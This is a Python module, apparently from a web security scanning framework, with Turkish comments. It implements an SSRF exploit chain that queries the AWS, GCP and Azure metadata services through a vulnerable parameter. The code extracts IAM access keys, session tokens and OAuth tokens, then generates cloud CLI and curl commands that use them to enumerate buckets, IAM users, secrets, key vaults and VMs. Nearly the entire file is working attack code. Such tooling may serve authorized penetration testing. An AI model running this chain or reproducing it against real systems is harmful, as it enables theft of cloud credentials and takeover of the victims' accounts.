"""SSRF -> Cloud Metadata -> Credential Exfil zinciri executor'u (AWS/GCP/Azure metadata problari,
bulut CLI komut onerileri).

websecure.core.chain_reactor paketinin parçası (O3 bölme; ChainExploitRunner bu
mixin'lerden oluşur — metot gövdeleri değişmedi)."""
from __future__ import annotations

from typing import (
    Any,
    Dict,
    List,
    Optional,
)
from websecure.core.chain_reactor._model import (
    ChainNode,
    ChainPath,
    _logger,
)
from websecure.core.chain_reactor._exec_base import _ExecutorBase


class _CloudSSRFExecutor(_ExecutorBase):
    """SSRF -> Cloud Metadata -> Credential Exfil zinciri executor'u (AWS/GCP/Azure metadata problari,"""

    def _exec_ssrf_cloud(
        self,
        path: "ChainPath",
        nodes: Dict[str, "ChainNode"],
    ) -> Optional[Dict[str, Any]]:
        """
        Execute SSRF -> Cloud Metadata -> IAM Credential Exfil chain.

        Steps:
        1. Probe AWS IMDSv1 role listing endpoint via SSRF.
        2. Probe GCP metadata service for service account tokens.
        3. Probe Azure IMDS for managed identity tokens.
        4. Extract IAM credentials / service account tokens.
        5. Build cloud CLI command list for follow-on exploitation.
        """
        ssrf_node = next(
            (nodes[nid] for nid in path.node_ids if "ssrf" in nodes[nid].vuln_type.lower()),
            None,
        )
        if not ssrf_node:
            return None

        url = ssrf_node.url
        param = ssrf_node.raw.get("parameter", ssrf_node.raw.get("param", "url"))
        _logger.info(f"[ChainExploitRunner] SSRF→Cloud: probing cloud metadata via {url}")

        import json as _json

        cloud_result: Optional[Dict[str, Any]] = None

        # --- AWS IMDSv1 ---
        cloud_result = cloud_result or self._probe_aws_metadata(url, param, _json)

        # --- GCP Metadata Service ---
        cloud_result = cloud_result or self._probe_gcp_metadata(url, param, _json)

        # --- Azure IMDS ---
        cloud_result = cloud_result or self._probe_azure_metadata(url, param, _json)

        if not cloud_result:
            _logger.info("[ChainExploitRunner] SSRF→Cloud: no cloud metadata retrieved")
            return None

        # Append cloud CLI exploitation commands based on provider
        cloud_result["cli_commands"] = self._build_cloud_cli_commands(cloud_result)
        cloud_result["ssrf_url"] = url
        cloud_result["ssrf_param"] = param
        return cloud_result

    def _probe_aws_metadata(
        self, url: str, param: str, _json: Any
    ) -> Optional[Dict[str, Any]]:
        """Probe AWS IMDSv1 for IAM role credentials."""
        aws_role_base = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
        try:
            r = self.session.get(
                self._build_inject_url(url, param, aws_role_base), timeout=8
            )
            role_name = r.text.strip().splitlines()[0].strip() if r.status_code == 200 else ""
            if not role_name or len(role_name) > 128:
                return None

            _logger.info(f"[ChainExploitRunner] AWS IMDSv1: role found: {role_name!r}")
            cred_url = f"{aws_role_base}{role_name}"
            r2 = self.session.get(
                self._build_inject_url(url, param, cred_url), timeout=8
            )
            if "AccessKeyId" not in r2.text:
                return None

            try:
                creds = _json.loads(r2.text)
            except (TypeError, ValueError) as _swallowed:
                _logger.debug("%s yutuldu: %r", "core.chain_reactor._exec_cloud._probe_aws_metadata", _swallowed)
                return None

            # Also grab instance identity for evidence
            identity_url = "http://169.254.169.254/latest/dynamic/instance-identity/document"
            identity: Dict[str, Any] = {}
            try:
                r3 = self.session.get(
                    self._build_inject_url(url, param, identity_url), timeout=6
                )
                identity = _json.loads(r3.text) if r3.status_code == 200 else {}
            except Exception as _e:
                _logger.debug(f"[ChainExploitRunner] Cloud identity probe failed: {_e!r}")

            return {
                "type": "SSRF→AWS IAM Credential Exfil",
                "provider": "aws",
                "role": role_name,
                "access_key": creds.get("AccessKeyId"),
                "secret_key": creds.get("SecretAccessKey"),
                "session_token": creds.get("Token"),
                "expiration": creds.get("Expiration"),
                "account_id": identity.get("accountId"),
                "region": identity.get("region"),
                "instance_id": identity.get("instanceId"),
                "impact": (
                    f"AWS IAM credentials extracted (role={role_name}) — "
                    "full cloud account compromise possible"
                ),
            }
        except Exception as exc:
            _logger.debug(f"[ChainExploitRunner] AWS probe failed: {exc!r}")
            return None

    def _probe_gcp_metadata(
        self, url: str, param: str, _json: Any
    ) -> Optional[Dict[str, Any]]:
        """Probe GCP metadata service for service account OAuth token."""
        gcp_token_url = (
            "http://metadata.google.internal/computeMetadata/v1/instance/"
            "service-accounts/default/token"
        )
        gcp_email_url = (
            "http://metadata.google.internal/computeMetadata/v1/instance/"
            "service-accounts/default/email"
        )
        gcp_project_url = (
            "http://metadata.google.internal/computeMetadata/v1/project/project-id"
        )
        try:
            # GCP metadata requires Metadata-Flavor: Google header — inject via SSRF
            r = self.session.get(
                self._build_inject_url(url, param, gcp_token_url),
                headers={"Metadata-Flavor": "Google"},
                timeout=8,
            )
            if r.status_code != 200 or "access_token" not in r.text:
                return None

            token_data = _json.loads(r.text)

            # Grab service account email and project id
            sa_email = ""
            project_id = ""
            try:
                r2 = self.session.get(
                    self._build_inject_url(url, param, gcp_email_url),
                    headers={"Metadata-Flavor": "Google"},
                    timeout=6,
                )
                sa_email = r2.text.strip() if r2.status_code == 200 else ""
                r3 = self.session.get(
                    self._build_inject_url(url, param, gcp_project_url),
                    headers={"Metadata-Flavor": "Google"},
                    timeout=6,
                )
                project_id = r3.text.strip() if r3.status_code == 200 else ""
            except Exception as _e:
                _logger.debug(f"[ChainExploitRunner] GCP metadata probe failed: {_e!r}")

            _logger.info(f"[ChainExploitRunner] GCP metadata: SA={sa_email!r}")
            return {
                "type": "SSRF→GCP Service Account Token Exfil",
                "provider": "gcp",
                "access_token": token_data.get("access_token"),
                "token_type": token_data.get("token_type"),
                "expires_in": token_data.get("expires_in"),
                "service_account": sa_email,
                "project_id": project_id,
                "impact": (
                    f"GCP service account token extracted (project={project_id}) — "
                    "full GCP resource access possible"
                ),
            }
        except Exception as exc:
            _logger.debug(f"[ChainExploitRunner] GCP probe failed: {exc!r}")
            return None

    def _probe_azure_metadata(
        self, url: str, param: str, _json: Any
    ) -> Optional[Dict[str, Any]]:
        """Probe Azure IMDS for managed identity token."""
        azure_token_url = (
            "http://169.254.169.254/metadata/identity/oauth2/token"
            "?api-version=2018-02-01&resource=https://management.azure.com/"
        )
        azure_instance_url = (
            "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
        )
        try:
            r = self.session.get(
                self._build_inject_url(url, param, azure_token_url),
                headers={"Metadata": "true"},
                timeout=8,
            )
            if r.status_code != 200 or "access_token" not in r.text:
                return None

            token_data = _json.loads(r.text)

            # Grab instance info
            sub_id = ""
            resource_group = ""
            try:
                r2 = self.session.get(
                    self._build_inject_url(url, param, azure_instance_url),
                    headers={"Metadata": "true"},
                    timeout=6,
                )
                if r2.status_code == 200:
                    instance = _json.loads(r2.text)
                    compute = instance.get("compute", {})
                    sub_id = compute.get("subscriptionId", "")
                    resource_group = compute.get("resourceGroupName", "")
            except Exception as _e:
                _logger.debug(f"[ChainExploitRunner] Azure IMDS probe failed: {_e!r}")

            _logger.info(f"[ChainExploitRunner] Azure IMDS: subscription={sub_id!r}")
            return {
                "type": "SSRF→Azure Managed Identity Token Exfil",
                "provider": "azure",
                "access_token": token_data.get("access_token"),
                "token_type": token_data.get("token_type"),
                "expires_in": token_data.get("expires_in"),
                "subscription_id": sub_id,
                "resource_group": resource_group,
                "impact": (
                    f"Azure managed identity token extracted (sub={sub_id}) — "
                    "full Azure subscription access possible"
                ),
            }
        except Exception as exc:
            _logger.debug(f"[ChainExploitRunner] Azure probe failed: {exc!r}")
            return None

    @staticmethod
    def _build_cloud_cli_commands(cloud_result: Dict[str, Any]) -> List[str]:
        """
        Build a list of cloud CLI commands for follow-on exploitation
        using the extracted credentials.
        """
        provider = cloud_result.get("provider", "")
        commands: List[str] = []

        if provider == "aws":
            ak = cloud_result.get("access_key", "")
            sk = cloud_result.get("secret_key", "")
            tok = cloud_result.get("session_token", "")
            prefix = (
                f"AWS_ACCESS_KEY_ID={ak} AWS_SECRET_ACCESS_KEY={sk}"
                + (f" AWS_SESSION_TOKEN={tok}" if tok else "")
            )
            commands = [
                f"{prefix} aws sts get-caller-identity",
                f"{prefix} aws s3 ls",
                f"{prefix} aws ec2 describe-instances --region us-east-1",
                f"{prefix} aws iam list-users",
                f"{prefix} aws secretsmanager list-secrets",
                f"{prefix} aws lambda list-functions",
                f"{prefix} aws rds describe-db-instances",
            ]

        elif provider == "gcp":
            tok = cloud_result.get("access_token", "")
            proj = cloud_result.get("project_id", "PROJECT_ID")
            commands = [
                f'curl -H "Authorization: Bearer {tok}" https://www.googleapis.com/auth/cloud-platform',
                f'gcloud config set auth/access_token_file <(echo {tok})',
                f'curl -H "Authorization: Bearer {tok}" "https://compute.googleapis.com/compute/v1/projects/{proj}/instances/aggregatedList"',
                f'curl -H "Authorization: Bearer {tok}" "https://storage.googleapis.com/storage/v1/b?project={proj}"',
                f'curl -H "Authorization: Bearer {tok}" "https://secretmanager.googleapis.com/v1/projects/{proj}/secrets"',
            ]

        elif provider == "azure":
            tok = cloud_result.get("access_token", "")
            sub = cloud_result.get("subscription_id", "SUBSCRIPTION_ID")
            commands = [
                f'curl -H "Authorization: Bearer {tok}" https://management.azure.com/subscriptions?api-version=2020-01-01',
                f'curl -H "Authorization: Bearer {tok}" "https://management.azure.com/subscriptions/{sub}/resources?api-version=2021-04-01"',
                f'curl -H "Authorization: Bearer {tok}" "https://management.azure.com/subscriptions/{sub}/providers/Microsoft.KeyVault/vaults?api-version=2021-10-01"',
                f'curl -H "Authorization: Bearer {tok}" "https://management.azure.com/subscriptions/{sub}/providers/Microsoft.Compute/virtualMachines?api-version=2021-07-01"',
            ]

        return commands
